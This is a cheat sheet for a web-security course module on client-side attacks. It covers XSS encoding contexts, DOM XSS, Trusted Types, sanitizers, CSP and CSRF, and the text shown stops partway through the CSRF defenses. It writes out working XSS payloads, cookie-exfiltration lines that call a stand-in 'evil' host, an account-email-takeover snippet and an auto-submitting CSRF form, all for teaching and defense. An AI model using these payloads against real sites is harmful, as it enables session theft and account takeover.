# Module 08 cheat sheet: Client-side attacks

> Plain-English notes for [Module 08](../modules/08-client-side/README.md). Read this when you don't have time to reread the module, or when you've forgotten everything. Every important fact, payload, header and lab answer is here, explained simply.
>
> **Spoiler note:** the lab answers (part 4) are written out in full.

**Contents**

1. [What this module is about](#1-what-this-module-is-about)
2. [Key terms](#2-key-terms)
3. [Topic by topic](#3-topic-by-topic)
   - [The browser is an interpreter you share with the attacker (README §1)](#31-the-browser-is-an-interpreter-you-share-with-the-attacker-readme-1)
   - [Reflected and stored XSS (§2)](#32-reflected-and-stored-xss-readme-2)
   - [Output contexts and encoding rules (§3)](#33-output-contexts-and-encoding-rules-readme-3)
   - [DOM-based XSS and Trusted Types (§4)](#34-dom-based-xss-and-trusted-types-readme-4)
   - [Sanitizers and mutation XSS (§5)](#35-sanitizers-and-mutation-xss-readme-5)
   - [CSP as an XSS safety net (§6)](#36-csp-as-an-xss-safety-net-readme-6)
   - [Cross-Site Request Forgery (§7)](#37-cross-site-request-forgery-csrf-readme-7)
   - [Clickjacking (§8)](#38-clickjacking-readme-8)
   - [Prototype pollution (§9)](#39-prototype-pollution-readme-9)
   - [postMessage bugs (§10)](#310-postmessage-bugs-readme-10)
   - [Open redirects (§11)](#311-open-redirects-readme-11)
   - [Other client-side bug classes (§12)](#312-other-client-side-bug-classes-readme-12)
   - [Worked example: a code review (§13)](#313-worked-example-a-code-review-readme-13)
   - [Further reading and ethics](#314-further-reading-and-ethics)
4. [Labs, with full answers](#4-labs-with-full-answers)
5. [Commands to remember](#5-commands-to-remember)
6. [Defense in depth](#6-defense-in-depth)
7. [Common mistakes](#7-common-mistakes)
8. [Interview questions, with short answers](#8-interview-questions-with-short-answers)
9. [If you remember nothing else](#9-if-you-remember-nothing-else)

---

## 1. What this module is about

Your server code can be perfect and your users can still be robbed **inside their own browsers**.

A browser runs whatever JavaScript a page from your site gives it, and that JavaScript acts with the logged-in user's powers. Client-side attacks abuse this in three ways:

| The attacker gets... | Name of the attack | What the server sees |
|---|---|---|
| **their code** running in your site's pages | XSS, DOM XSS, prototype-pollution gadgets | Normal, logged-in requests |
| the browser to **send** requests for the user | CSRF | Normal, logged-in requests |
| your page **shown under their control** (hidden in a frame) | Clickjacking | Normal, logged-in clicks |

In every case the server sees **perfectly authenticated, perfectly normal requests**. That's why these bugs are hard to spot from the server side.

The module goes from the HTML parser upwards:
- **Output contexts:** why "escape everything" is not one rule but several, one per place the data lands.
- **Sanitizers** (for when users are allowed to send HTML) and **mutation XSS**, which fights them.
- **Trusted Types:** the browser feature that fixes DOM XSS like a type system.
- **CSRF** and its three modern defenses.
- **JavaScript-specific bugs** that come with rich front-ends: prototype pollution, `postMessage`, open redirects.

> **The one big idea:** the browser is an interpreter (a program that runs code) that you share with the attacker. Any time attacker-controlled data reaches a spot where the browser treats text as **code** (HTML tags, JavaScript, a URL), the attacker's code runs as your user. Stop it at every spot with the right encoding, safe APIs, and browser-enforced policies (CSP, Trusted Types, SameSite, `frame-ancestors`).

**Before this module:** Module 06 ([web fundamentals](../modules/06-web-fundamentals/README.md): the Same-Origin Policy, cookies, CSP basics, Fetch Metadata). Python 3.10+. Node 18+ for the prototype pollution lab (`/opt/node22/bin/node` in the course image; plain `node` works on a Mac with Homebrew).

**After this module you should be able to:**
- Explain reflected, stored and DOM-based XSS using the words *source* (where attacker data comes in) and *sink* (where it gets run), and the browser's parsing steps.
- Pick the right encoding for each output context: HTML text, attribute, URL, JavaScript string, CSS, and data inside `<script>`.
- Exploit stored XSS in a page with two contexts, and patch it with contextual encoding plus a strict CSP.
- Explain how HTML sanitizers like DOMPurify work, what mutation XSS is, and when to sanitize instead of encode.
- Design a Trusted Types rollout that removes DOM XSS sinks.
- Exploit CSRF from cross-site and same-site positions, and patch it with SameSite cookies, Origin/Fetch-Metadata checks and synchronizer tokens.
- Explain clickjacking, `postMessage` origin bugs and open redirects, and where each shows up in OAuth.
- Exploit server-side prototype pollution in Node, and patch both the pollution **source** and the **gadget**.

---

## 2. Key terms

| Term | Plain meaning |
|---|---|
| **Origin** | Scheme + host + port, e.g. `https://app.bank.example:443`. The browser's unit of isolation. Two URLs are *same-origin* only if all three match. |
| **Site** | The *registrable domain* (the part you buy), e.g. `bank.example`. `app.bank.example` and `blog.bank.example` are **different origins but the same site**. |
| **SOP (Same-Origin Policy)** | The browser rule: a page from one origin can't **read** another origin's responses or pages. It does **not** stop a page from **sending** requests to another origin. |
| **XSS (Cross-Site Scripting)** | An attacker's JavaScript runs in a victim's browser, inside your origin. |
| **Payload** | The attacker's input, e.g. `<script>...</script>`. |
| **Source** | Where attacker-influenced data enters: a URL, a form field, `location.hash`, a `postMessage`. |
| **Sink** | A place that treats a string as code or markup: `innerHTML`, `eval`, an `href`, an `on*` attribute. XSS = a source reaching a sink. |
| **Output context** | *Where* in the page a value lands (between tags, inside an attribute, inside a URL, inside a script). Each needs different encoding. |
| **Encoding / escaping** | Rewriting dangerous characters into a harmless form for one context, e.g. `<` → `&lt;`. |
| **HTML entity** | An escaped character in HTML: `&lt;` (`<`), `&gt;` (`>`), `&amp;` (`&`), `&quot;` (`"`), `&#39;` or `&#x27;` (`'`). |
| **Tokenizer / parser** | The part of the browser that reads the bytes of a page and splits them into tags, attributes and text. |
| **DOM** | Document Object Model: the tree of elements the browser builds from the HTML. JavaScript reads and changes it. |
| **Event handler** | An `on*` attribute like `onerror`, `onload`, `onmouseover`, `onclick`. Its value is JavaScript. |
| **CSP (Content Security Policy)** | A response header that tells the browser which scripts may run (and more). A safety net for XSS. |
| **Nonce** | "Number used once": a random value per response. A CSP nonce lets only `<script nonce="that-value">` run. |
| **`'strict-dynamic'`** | A CSP keyword: scripts that a nonce'd script loads are trusted too. Lets you drop host allowlists. |
| **Trusted Types** | A browser feature that makes dangerous DOM sinks refuse plain strings. Only approved "policy" functions can make the allowed values. |
| **Sanitizer** | A library that takes HTML and removes the dangerous parts but keeps safe formatting (DOMPurify, nh3). |
| **mXSS (mutation XSS)** | Sanitized HTML that turns dangerous when the browser re-parses it. |
| **Namespace** | HTML, SVG and MathML each have their own parsing rules inside the same page. Switching between them causes parser surprises. |
| **CSRF (Cross-Site Request Forgery)** | Making a victim's browser send a state-changing request (like a transfer) to a site they're logged in to. |
| **State-changing** | A request that changes something on the server (send money, change email), not just reads. |
| **Ambient authority / ambient credentials** | Credentials the browser attaches automatically, without the page asking: cookies, HTTP auth, client certificates, Kerberos/NTLM, IP-based trust. |
| **SameSite** | A cookie attribute: `Strict` (never sent from other sites), `Lax` (sent from other sites only on top-level GET navigations), `None` (always sent; needs `Secure`). |
| **`__Host-` prefix** | A cookie name starting `__Host-` is only accepted if it has `Secure`, `Path=/` and **no** `Domain`. So sibling subdomains can't set or overwrite it. |
| **`HttpOnly`** | Cookie flag: JavaScript can't read the cookie. Stops cookie theft, **not** misuse of the session. |
| **Origin header** | A request header the browser adds saying which origin started the request. |
| **Fetch Metadata** | Request headers the browser adds: `Sec-Fetch-Site` (`same-origin` / `same-site` / `cross-site` / `none`), `Sec-Fetch-Mode`, `Sec-Fetch-Dest`. |
| **Forbidden header** | A header page JavaScript isn't allowed to set (e.g. `Origin`, `Sec-Fetch-*`, `Cookie`). The server can trust them to come from the browser. |
| **Synchronizer token (CSRF token)** | A secret value put in your own forms and checked on submit. Other sites can't read it. |
| **HMAC** | A keyed hash: `HMAC(secret_key, message)`. Only someone with the key can make a valid one. |
| **Double-submit cookie** | A CSRF defense: the same token in a cookie and in the form/header; the server checks they match. |
| **Cookie tossing** | A sibling subdomain setting a cookie for the parent domain, to plant a value. |
| **CORS / preflight** | CORS lets a server opt in to cross-origin reads. A *preflight* is an `OPTIONS` request the browser sends first for "unusual" requests (like `Content-Type: application/json`). |
| **Clickjacking (UI redressing)** | Hiding your page in an invisible frame over a decoy so the victim clicks your real button. |
| **`frame-ancestors`** | CSP directive saying which sites may put your page in a frame. `'none'` = nobody. |
| **Prototype** | In JavaScript, the object another object inherits missing properties from. Plain objects inherit from `Object.prototype`. |
| **Prototype pollution** | Writing properties onto `Object.prototype` (via `__proto__`), so every object inherits them. |
| **Gadget** | Existing code that does something dangerous when a polluted (or otherwise attacker-set) property is present. |
| **Realm** | One JavaScript world: a Node process, or one browser page/frame. Pollution affects the whole realm. |
| **`postMessage`** | The official way for windows and frames from different origins to send messages to each other. |
| **Open redirect** | An endpoint that redirects to any URL the attacker picks, e.g. `/login?next=https://evil.example`. |
| **SRI (Subresource Integrity)** | `<script integrity="sha384-...">`: the browser refuses the file if its hash changed. |
| **WAF / DAST / SAST / SCA** | Web Application Firewall; dynamic scanning of the running app; static scanning of the code; scanning your dependencies for known-vulnerable versions. |
| **Exfiltrate** | Secretly send data out to the attacker. |

---

## 3. Topic by topic

### 3.1 The browser is an interpreter you share with the attacker (README §1)

**One-line idea:** a web page is a program. If attacker text gets in, it can become part of the program.

**Analogy:** you hand a translator a speech to read aloud. If someone slips a line into your speech, the translator reads it in your voice, to your audience.

**How the browser processes a response** (each step is a different parser with different "special" characters):

1. **HTML tokenizer.** Reads the raw bytes and splits them into tags, attributes and text. It has many *states*: normal text ("data"), "tag open", attribute values (double-quoted, single-quoted, unquoted), **RCDATA** (inside `<textarea>` and `<title>`: only the closing tag is special), **RAWTEXT** (inside `<style>`), and script data.
2. **Tree builder.** Builds the DOM. It has repair rules for broken HTML: the "adoption agency" algorithm (fixing mis-nested tags), *foster parenting* (moving stray content out of tables), and *namespace switches* (into SVG or MathML). **This is where mutation XSS lives** (§5).
3. **From the DOM, values go to more parsers:**
   - the **URL parser** for `href` and `src`
   - the **JavaScript engine** for `<script>`, `on*` handlers, `javascript:` URLs, `eval`, `setTimeout("string")`
   - the **CSS parser** for `style`, `url()`, and (in old Internet Explorer) `expression()`
4. **Later, your own client-side JavaScript writes MORE input into the DOM**, e.g. `el.innerHTML = location.hash`. That's **DOM XSS**, and the server never sees it.

**Definition to remember:** **XSS = attacker-controlled data reaches a sink that the browser treats as code, in your origin.**

Because each parser has different special characters, **output encoding must be contextual**: it must match the parser state at the exact spot where the data lands.

**The four kinds of XSS:**

| Kind | Where the payload lives | Who processes it | Does the server see the payload? |
|---|---|---|---|
| **Reflected** | In the request (query string, path, form), echoed straight back in the response | Server template, then browser HTML parser | Yes, in the same request |
| **Stored** | In the database (a comment, profile, filename), shown later to other users | Server template, then browser | Yes, when it's saved |
| **DOM-based** | URL fragment (`#...`), `postMessage`, `localStorage`, `window.name`, read by client JS and written to a sink | Client JavaScript only | Often **no**: fragments never leave the browser |
| **Blind** (stored) | Fires later in an internal tool (admin panel, log viewer, support desk) | Someone else's browser, later | Yes, but you only find out via a callback to your server |

> **Interview tip: define XSS by impact, not by `alert(1)`.** Say: "an attacker runs JavaScript in the victim's session on our origin, so they can do anything the user can: read the page, call APIs with the user's cookies, change the password, exfiltrate data. `HttpOnly` only stops them *reading* the cookie, not *using* the session."

---

### 3.2 Reflected and stored XSS (README §2)

#### How it works and breaks (§2.1)

**Reflected XSS** (Python/Flask):
```python
@app.get("/search")
def search():
    q = request.args.get("q", "")
    return f"<h1>Results for {q}</h1>"           # element content, no encoding
```
Attack link: `GET /search?q=<script>fetch('//evil/c?'+document.cookie)</script>`
1. The attacker sends a victim this link.
2. The server pastes `q` straight into the HTML.
3. The victim's browser sees a real `<script>` tag and runs it.
4. `fetch('//evil/c?'+document.cookie)` sends the victim's cookies to the attacker's server `evil` (`//` = "same scheme as this page").

**Stored XSS** (the Lab 08.1 template):
```python
f'<span class="author" title="{c["author"]}">{c["author"]}</span><p class="text">{c["text"]}</p>'
```
`author` lands in **two** contexts: inside the `title="..."` attribute, and as element text. Two classic payloads for the attribute:

| Payload (as the author name) | What happens, piece by piece |
|---|---|
| `"><svg onload=alert(document.domain)>` | `"` closes the `title` attribute. `>` closes the `<span>` tag. `<svg onload=...>` starts a **new element** whose `onload` runs as soon as it's added. "Attribute → element breakout." |
| `" onmouseover="alert(1)" x="` | `"` closes `title`. ` onmouseover="alert(1)"` **adds a new attribute** to the same tag. ` x="` opens a junk attribute that swallows the template's leftover closing `"`, so the HTML stays valid. "Stay in the tag, add a handler." Runs when the mouse moves over the name. |

`alert(document.domain)` is the polite proof: it shows *which origin* the script runs in.

#### What attackers really do with XSS (§2.2)

```js
// 1. Read anything the user can see, and same-origin APIs
fetch('/api/me', {credentials: 'include'}).then(r => r.text())
  .then(t => navigator.sendBeacon('https://evil.example/x', t));
// 2. Act as the user (CSRF tokens are readable from the page)
const tok = document.querySelector('[name=csrf_token]').value;
fetch('/account/email', {method: 'POST', body: new URLSearchParams({email: 'attacker@evil', csrf_token: tok})});
```
1. **Steal data:** call your API with the user's cookies (`credentials: 'include'`), then `sendBeacon` posts the answer to the attacker.
2. **Act as the user:** read the CSRF token from the page and change the account email to the attacker's. Then "forgot password" gives the attacker the account. **This is why CSRF defenses don't survive XSS.**
3. **Stay around (persist):** register a *service worker* (a background script that can intercept every request, possible if there's a way to upload a same-origin JS file), poison `localStorage`, record keystrokes in password fields, or show a pixel-perfect fake login form **on the real site**.

#### The fix (§2.3)

```python
import html
e = lambda s: html.escape(s, quote=True)          # & < > " '  → entities
f'<span class="author" title="{e(author)}">{e(author)}</span><p class="text">{e(text)}</p>'
```
`html.escape(s, quote=True)` turns `&` → `&amp;`, `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`, `'` → `&#x27;`.

**Better: let the framework do it.** Use auto-escaping templates: Jinja2 `autoescape=True`, React JSX, Go `html/template`, Rails ERB (on by default). And **never** use their escape hatches with user data:

| Framework | Escape hatch (turns escaping off) |
|---|---|
| Jinja2 / Django | `\|safe`, `Markup()` |
| React | `dangerouslySetInnerHTML` |
| Vue | `v-html` |
| Angular | `[innerHTML]` |
| Rails | `raw`, `html_safe` |
| Go | `template.HTML` |

**Why the fix works:** the tokenizer reads `&lt;` as the *character* `<`, as text. It can never start a tag. `&quot;` can never close an attribute value. The payload is displayed, not run.

**What the fix does NOT cover:**
- URL, JavaScript and CSS contexts (§3).
- DOM XSS (§4): it happens in the browser, after the server is done.
- HTML you *mean* to render, like rich-text comments (§5).

#### How to detect it in production (§2.4)

- **CSP violation reports** (`report-to`) for `script-src-elem` (a blocked `<script>`) and `script-src-attr` (a blocked inline handler).
- **WAF logs** containing `<script`, `onerror=`, `javascript:`.
- **Blind-XSS canaries** in support tools: payloads that call home if an admin's browser ever runs them.
- **DAST** that posts unique markers and checks where they come back.
- **SAST rules** flagging `|safe` / `dangerouslySetInnerHTML` used with non-constant data.

---

### 3.3 Output contexts and encoding rules (README §3)

**One-line idea:** the right escaping depends on *where* the value lands. **This table is the core of XSS prevention. Learn it.**

**Analogy:** writing someone's name into a letter, onto an envelope, and into a phone number field are three different jobs. A rule that keeps the letter tidy won't stop a fake phone number.

| # | Context | Example | Rule | Classic failure |
|---|---|---|---|---|
| 1 | **HTML element content** | `<p>{x}</p>` | HTML-entity encode `& < > " '` | None, if encoded |
| 2 | **Quoted attribute** | `<input value="{x}">` | HTML-entity encode, **including the quote character** | A single-quoted attribute (`value='{x}'`) plus an encoder that skips `'` |
| 3 | **Unquoted attribute** | `<input value={x}>` | **Don't. Always quote.** A space, `/`, `>` and more end the value | `x onfocus=alert(1) autofocus`: the space ends the value, then two new attributes; `autofocus` focuses it at once, firing `onfocus` with no click |
| 4 | **URL attribute** | `<a href="{x}">`, `src`, `action`, `formaction` | Check the **scheme** against an allowlist (`https:`, `mailto:`) on the *parsed* URL, then attribute-encode. Percent-encode any parts you build yourself | `javascript:alert(1)`, `JaVaScRiPt:` (case), `java\tscript:` (tab inside; the browser removes it), `data:text/html,...` |
| 5 | **JS string inside `<script>`** | `var n = "{x}";` | JS-escape every non-alphanumeric as `\xHH` / `\uHHHH`, **and** make sure `</script>` can't appear | `</script><script>alert(1)</script>`: the **HTML** parser ends the script block before JavaScript even runs |
| 6 | **Data blob for JS** | `<script>window.DATA = {x}</script>` | `json.dumps(x)`, then replace `<`, `>`, `&`, U+2028, U+2029 with `\uXXXX`. Or put the JSON in `<script type="application/json" id=d>` and read it with `JSON.parse(d.textContent)` | Raw JSON containing `</script>` |
| 7 | **Event handler attribute** | `<div onclick="go('{x}')">` | Two parsers: HTML-attribute decoding happens **first**, so `&#39;` turns back into `'` before JS sees it. **Avoid; attach handlers in JS** | `&#39;);alert(1)//` |
| 8 | **CSS** | `<div style="color: {x}">` | Strict allowlist (e.g. a regex for `#hex` colours) | `red; background:url(//evil/leak?...)`: ends the colour, adds a background that loads an attacker URL (CSS data exfiltration) |
| 9 | **`<textarea>`, `<title>` (RCDATA)** | `<textarea>{x}</textarea>` | HTML-encode | `</textarea><script>...`: closes the textarea early |
| 10 | **HTML comments, `<style>`, `<script>`** (with HTML-encoding) | anything | **Not a safe place for user data at all** | |

U+2028 and U+2029 are the Unicode "line separator" and "paragraph separator". Old JavaScript engines treated them as line breaks inside strings, which broke out of them.

#### The double-parsing trap (context 7), step by step

Template: `<a onclick="search('{{ q|e }}')">` (Jinja `|e` = HTML-escape). Attacker sets `q = ');alert(1)//`.

1. **HTML-encoding runs:** the page contains `search('&#39;);alert(1)//')`. Looks safe.
2. **The browser decodes the attribute value first:** `&#39;` becomes `'` again. The value is now `search('');alert(1)//')`.
3. **The JS engine runs that:** `search('')` ends, then `alert(1)` runs, then `//` comments out the rest.

HTML encoding is wrong for the inner (JS) context. JS escaping alone is wrong for the outer (attribute) context. **Fix: don't mix contexts.**
```html
<a data-q="{{ q|e }}">          <!-- plain attribute: HTML-escaping is correct here -->
<script>el.addEventListener('click', () => search(el.dataset.q))</script>
```
The value is read as data (`el.dataset.q`), never parsed as code.

> **Pitfall:** `urllib.parse.quote()` / `encodeURIComponent()` is **not** XSS protection for `href`. `javascript:alert(1)` survives URL-encoding just fine. **The scheme check is what matters.**

**A safe `href` helper:**
```python
from urllib.parse import urlsplit
def safe_href(url: str) -> str:
    u = urlsplit(url.strip())
    if u.scheme.lower() not in ("http", "https", "mailto") and not (u.scheme == "" and url.startswith("/") and not url.startswith("//")):
        return "#"
    return html.escape(url, quote=True)
```
1. Parse the URL (after stripping spaces). Python's `urlsplit` also removes tabs and newlines, like browsers do, so `java\tscript:` is seen as `javascript`.
2. Allow it only if the scheme is `http`, `https` or `mailto`, **or** it's a relative path starting with one `/` (but not `//`, which means "another host").
3. Otherwise return `#` (a harmless link).
4. Then HTML-attribute-encode it, because it still goes inside `href="..."`.

> **Note (not in the README):** this helper stops script, but a path like `/\evil.example` passes it, and browsers treat `/\` like `//`, so it becomes a link to another site. Fine against XSS, but don't reuse it as an open-redirect check (§3.11 has a stricter one).

---

### 3.4 DOM-based XSS and Trusted Types (README §4)

#### Sources and sinks, entirely in the browser (§4.1)

**One-line idea:** your own front-end JavaScript takes attacker data and writes it somewhere dangerous. The server never gets involved.

| Sources (attacker can influence) | Sinks (treat strings as code or markup) |
|---|---|
| `location.hash` / `search` / `href` | `element.innerHTML` / `outerHTML` / `insertAdjacentHTML` |
| `document.referrer` | `document.write` / `writeln` |
| `window.name` (survives navigation to another site) | `eval`, `new Function`, `setTimeout("str")`, `setInterval("str")` |
| `postMessage` `event.data` | `element.setAttribute('on*', ...)`, `el.src/href = "javascript:..."` |
| `localStorage` / `sessionStorage` | jQuery `$(html)`, `.html()`, `.append(html)` |
| `document.cookie` | `location =` / `location.href =` (with `javascript:` URLs) |
| URL params read by SPA routers | `script.src = ...`, `script.text = ...` |
| | React `dangerouslySetInnerHTML`, Vue `v-html`, Angular `bypassSecurityTrust*` |

**Vulnerable:**
```js
// "Welcome back, <name>" from the fragment: https://app/#name=<img src=x onerror=alert(1)>
const name = decodeURIComponent(location.hash.split("name=")[1] || "");
document.getElementById("greet").innerHTML = "Welcome back, " + name;
```
1. The attacker sends `https://app/#name=<img src=x onerror=alert(1)>`.
2. The part after `#` (the fragment) is **never sent to the server**. Server logs and WAFs see nothing.
3. The script reads it and assigns it to `innerHTML`, which parses it as HTML.
4. `<img src=x>` fails to load (`x` isn't an image), so `onerror` runs `alert(1)`.

**Patched:**
```js
document.getElementById("greet").textContent = "Welcome back, " + name;   // text sink, never parsed as HTML
```
`textContent` inserts plain text. Nothing is ever parsed as HTML.

**Why payloads use `onerror` / `onload`:** `innerHTML` does **not** run `<script>` elements it inserts, but it **does** run event handlers like `<img onerror>` and `<svg onload>`.

#### Trusted Types: the type-system fix (§4.2)

**One-line idea:** make dangerous sinks refuse plain strings, so only reviewed code can feed them.

**Analogy:** a bank vault that only accepts sealed, stamped envelopes. Anyone can write a note, but only the one clerk with the stamp can make an envelope the vault accepts. To audit the vault, you audit the clerk.

Trusted Types is a W3C spec. It's in Chromium-based browsers since version 83; Firefox and Safari support arrived more recently. Turn it on with a CSP header:
```
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types app-sanitizer
```
- `require-trusted-types-for 'script'`: sinks like `innerHTML`, `eval` and `script.src` now reject plain strings.
- `trusted-types app-sanitizer`: only a policy named `app-sanitizer` may be created.

```js
// Only this policy can mint TrustedHTML. Review this one function instead of every innerHTML.
const policy = trustedTypes.createPolicy("app-sanitizer", {
  createHTML: (s) => DOMPurify.sanitize(s, {RETURN_TRUSTED_TYPE: false}),
});
el.innerHTML = policy.createHTML(userHtml);   // OK: a TrustedHTML object
el.innerHTML = userHtml;                       // TypeError + CSP violation report
```
The typed objects are `TrustedHTML` (for HTML sinks), `TrustedScript` (for `eval`-like sinks) and `TrustedScriptURL` (for `script.src`).

**Why it matters:**
- DOM XSS is a *data-flow* problem spread over a huge codebase: thousands of places could write to `innerHTML`.
- Trusted Types turns it into a *type* problem the **browser enforces at runtime**.
- You audit it by grepping for `createPolicy`: a handful of functions, not thousands of sinks.
- Google reported that Trusted Types plus strict CSP essentially eliminated DOM XSS in apps that adopted them.

**How to roll it out safely:**
1. Ship `Content-Security-Policy-Report-Only: require-trusted-types-for 'script'`. Nothing breaks; the browser just reports every string that hits a sink.
2. Fix each reported call site (use `textContent`, or route through a policy).
3. Switch to the enforcing `Content-Security-Policy` header.

**What it doesn't cover:** bugs inside your own policy (if `createHTML` returns its input unchanged, you gained nothing), and attacks that don't use a sink (logic bugs, HTML-only injection).

#### How to detect DOM XSS (§4.3)

- **Trusted Types violation reports** from production browsers.
- **DOM Invader** (in Burp Suite) style instrumentation while testing: it tracks marker strings from sources to sinks.
- **SAST** for sources flowing to sinks (Semgrep / CodeQL JavaScript rules).
- **Code review grep** for `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `dangerouslySetInnerHTML`, `v-html`.

---

### 3.5 Sanitizers and mutation XSS (README §5)

**One-line idea:** when users are *supposed* to send HTML (rich-text comments, Markdown output, emails), you can't encode it all (that would destroy the formatting). So you **sanitize**: parse it, walk the tree, keep only allowlisted elements and attributes, then serialize it back.

**Analogy:** airport security. You don't ban all bags (encoding everything); you open each bag and remove what isn't on the allowed list.

#### How DOMPurify works (§5.1)

1. **Parse the input with the browser's own HTML parser** (`DOMParser` or a `<template>` element), so it sees exactly what the browser will build.
2. **Walk the DOM tree:**
   - element not in `ALLOWED_TAGS` → remove it (or keep only its text)
   - attribute not in `ALLOWED_ATTR` → remove it; `on*` handlers are **always** removed
   - URL attributes → scheme allowlist (no `javascript:`; no `data:` except safe images)
   - **namespace confusion checks** → SVG/MathML elements in the wrong namespace are removed
   - **DOM clobbering checks** → `id`/`name` values like `attributes` or `createElement` are removed (they could overwrite built-in properties, see §3.12)
3. **Serialize** to a string, or return a DOM node, or a `TrustedHTML`.

**Key design choice:** DOMPurify uses **the browser's parser**, so it cleans the same tree the browser will build. Server-side sanitizers that use a *different* parser (regex, an XML parser, an old HTML parser) suffer from **parser differentials**: the sanitizer and the browser disagree about what the HTML means, and the attacker lives in the gap.

#### How it breaks: mutation XSS (mXSS) (§5.2)

**The problem:** turning a DOM into a string and parsing that string again **doesn't always give the same DOM**. Things that cause this:
- namespace switches (`<svg>`, `<math>`)
- `<noscript>` (parsed differently when scripting is on vs off; sanitizers often parse with scripting off)
- `<style>` inside SVG/MathML ("foreign content"), where it's normal markup instead of raw text
- `<table>` foster parenting (stray content gets moved out of the table)

So an inert tree can become active after `el.innerHTML = sanitized`:
```html
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
<!-- sanitizer's tree: the <img> is text inside <style>  → "safe" -->
<!-- after serialize + re-parse by innerHTML: <style> lands in a different namespace → <img> becomes an element → fires -->
```
Step by step:
1. The sanitizer parses it. In its tree, `<style>` is an HTML style element, so `<img ...>` inside is just **text**. Nothing to remove.
2. The sanitizer serializes the tree back to a string.
3. `innerHTML` parses that string again. This time the `<math>`/`<mglyph>` rules put `<style>` in the **MathML namespace**, where it's not raw text.
4. Now `<img src=x onerror=alert(1)>` is a **real element**, and its handler fires.

The `<math><mtext>…<mglyph><style>` shape is from Michał Bentkowski's **2020** "Mutation XSS via namespace confusion" bypass (DOMPurify < 2.0.17, listed in Further reading). His 2019 bypass of 2.0.0 used a different trick (`<svg></p><style>…`). Same family, different year.

**Defenses:**
1. Keep DOMPurify **up to date** (each bypass gets patched).
2. Sanitize **as close to the sink as possible** (right before `innerHTML`).
3. Return a **DOM fragment or TrustedHTML** (`RETURN_DOM`, `RETURN_TRUSTED_TYPE`) instead of a string, so there's no second parse.
4. **Never change sanitized HTML afterwards** (no string concatenation, no regex "cleanup").

**Server-side sanitizing:**
- Python: **`nh3`** (a binding to the Rust `ammonia` library). **`bleach` is deprecated.**
- Java: the **OWASP Java HTML Sanitizer**.
- Use a minimal allowlist: `b i em strong a[href] p ul ol li code pre` (`a[href]` = `<a>` with only an `href` attribute).
- When possible, show user content in a **sandboxed `<iframe>`** or on a separate **user-content origin** (like `googleusercontent.com`), so even a bypass can't touch your main origin.

---

### 3.6 CSP as an XSS safety net (README §6)

(Recap from Module 06.) **One-line idea:** even if an injection slips through, a strict CSP tells the browser not to run it.

**Analogy:** a guest list at the door. Only people with today's wristband (the nonce) get in, however they reached the door.

**The strict policy:**
```
script-src 'nonce-R' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```
| Piece | Meaning |
|---|---|
| `script-src 'nonce-R'` | Only `<script nonce="R">` runs. `R` is a fresh random value **per response**, so the attacker can't guess it. |
| `'strict-dynamic'` | Scripts loaded by a nonce'd script are trusted too (so loaders work without host lists). |
| `object-src 'none'` | No `<object>`/`<embed>` plugins (an old way to run script). |
| `base-uri 'none'` | No `<base href>` tag, which could make your relative script URLs load from the attacker's host. |

**What it blocks:** injected `<script>` (no nonce), **all** inline event handlers (`onerror=`, `onload=`; they can never carry a nonce), and `javascript:` URLs. That covers all five payloads in Lab 08.1.

**Try it with the lab's checker:** remove the escaping from the patched server and rerun the exploit. Every sink is still found, and every one is reported as **blocked by CSP**. (Part 4 shows the real output.)

**What CSP does NOT stop:**
1. **HTML injection for phishing or UI tricks.** A fake login form needs no script.
2. **Dangling markup injection.** The attacker injects `<img src='https://evil/?` with no closing quote. The browser treats everything after it, up to the next `'`, as part of the URL, so following page content (including CSRF tokens) is sent to `evil`. Chrome blocks URLs containing raw `\n` and `<`, which limits this.
3. **Script gadgets:** trusted libraries that read DOM attributes and evaluate them (e.g. a framework that runs code from `data-*` attributes). The library has the nonce, so CSP allows it.
4. **DOM XSS through a sink in your *own* nonce'd script.** That's what Trusted Types is for.
5. **Abuse of the session via form auto-submit** if any inline JS is allowed.

Also (from interview Q6): nonce leaks or nonce reuse (e.g. a cached page that always serves the same nonce) defeat it, and pages where the policy isn't applied at all (e.g. a JSON endpoint rendered as HTML because `X-Content-Type-Options: nosniff` is missing).

---

### 3.7 Cross-Site Request Forgery (CSRF) (README §7)

#### How it works (§7.1)

**One-line idea:** another site makes the victim's browser send a request to your site, and the browser helpfully attaches the victim's cookies.

**Analogy:** a stranger hands your assistant a signed-looking memo, "pay Mallory $300", and your assistant pays because it came through your mailbox. The assistant never checked who *wrote* the memo.

The SOP stops `evil.example` from **reading** your responses, but **not** from making the browser **send** requests to you. Cookies are attached automatically (ambient authority), subject to SameSite.

Step by step:
1. The victim is logged in to the bank (has a session cookie).
2. The victim visits `https://evil.example`.
3. That page contains:
   ```html
   <form action=https://bank/transfer method=POST>
     <input name=to value=mallory> ...
   </form>
   <script>form.submit()</script>
   ```
4. The form submits itself. The browser sends `POST /transfer` with `Cookie: session=VICTIM`.
5. The bank sees a valid session and does the transfer.

The attacker never sees the response, and doesn't need to: **the money already moved**.

#### Attack surface and preconditions (§7.2)

CSRF needs all three:
1. **A state-changing action protected only by ambient credentials**: cookies, HTTP auth, client certs, Kerberos/NTLM, or IP-based trust.
2. **Predictable request parameters**: no secret per-session token the attacker would have to guess.
3. **A request shape a cross-site page can produce:**
   - a form POST with body type `application/x-www-form-urlencoded`, `multipart/form-data` or `text/plain` (the only three a form can send)
   - a GET via `<img>` or a link/navigation
   - **Not** a JSON body with `Content-Type: application/json`: that needs a CORS preflight, so it only works with a CORS misconfiguration too, **or** a server that accepts `text/plain` and parses it as JSON anyway.

**Variants:**
- **Login CSRF:** log the victim into the *attacker's* account. Their later actions (saving a card, search history) land in the attacker's account.
- **CSRF on GET:** `<img src=/admin/delete?id=1>`. Loading an "image" does the action.
- **Same-site CSRF:** from a compromised or user-content **subdomain** (e.g. `blog.bank.example`). It's the same *site*, so **SameSite doesn't apply**.

#### The three modern defenses (§7.3; Lab 08.2 implements all three)

**(a) SameSite cookies** (enforced by the browser):
```
Set-Cookie: __Host-session=…; Path=/; Secure; HttpOnly; SameSite=Lax
```
| Piece | Why |
|---|---|
| `__Host-` name prefix | Browser only accepts it with `Secure`, `Path=/` and no `Domain`, so a sibling subdomain can't plant or overwrite it |
| `Secure` | Only sent over HTTPS |
| `HttpOnly` | JavaScript can't read it |
